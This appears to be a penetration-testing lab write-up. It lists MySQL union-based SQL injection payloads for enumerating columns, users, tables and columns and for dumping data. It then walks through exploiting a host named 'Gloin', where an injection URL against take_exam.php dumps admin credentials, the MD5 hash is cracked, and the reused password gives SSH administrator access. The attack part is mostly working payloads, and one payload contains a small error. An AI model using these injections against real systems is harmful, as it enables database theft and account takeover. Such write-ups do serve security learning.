### SQL injection examples and potentially useful injections
Once you are able to successfully inject some SQL and get a response the below injections can be good to use to get a sense of how the database is structured and what resources can be accessed. for these examples, the queries will start with id=-1' to inject the commands and end with a comment. Adjust accordingly.
* `?id=1' order by 2 --+`
  * This injection can be used to find out how many columns are in the database. Start with changing the 2 to a 1 then increase by 1 until an error is returned. Once it errors the number of total columns is the highest number that injected without error.

* `?id=-1' union select 1,user(),database() --+`
  * This SQL command can be used to gather the name of the SQL user and the name of the database.

* `?id=-1' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database() --+`
  * This SQL query, if returned successful, will return the names of all tables in the database

* `?id=-1' union select 1,group(column_name),3 from information_schema.columns where table_schema=database() --+`
  * This SQL query will return the names of all the table columns

* `?id=-1' union select 1,group_concat(column1),group_concat(column2) from table --+`
  * Finally, we can get some information out of the database. Run this using column names from the previous command and then the table name from the command before that.

* There is also a convenient SQL injection cheat sheet that can be accessed [here](http://pentestmonkey.net/cheat-sheet/sql-injection/mysql-sql-injection-cheat-sheet)

### Exploiting Gloin

* To start off I was able to log in using `' 1=1` in the code field. However, this ended up being useless.
* Looking at exploit DB I was able to find some [help](https://www.exploit-db.com/exploits/50398) quickly.
* Running the following command I was able to dump the admin username and hashed (MD5) password
  * `https://10.0.5.31/entrance_exam/take_exam.php?id=%27+UNION+SELECT+1,username||%27;%27||password,3,4,5,6,7+FROM+admin_list;`
* The take_exam.php page was essential to get a response on the web page.
* I then cracked the hash password using md5decrypt.net.
* Due to poor configuration the same password got me Administrator ssh access to Gloin.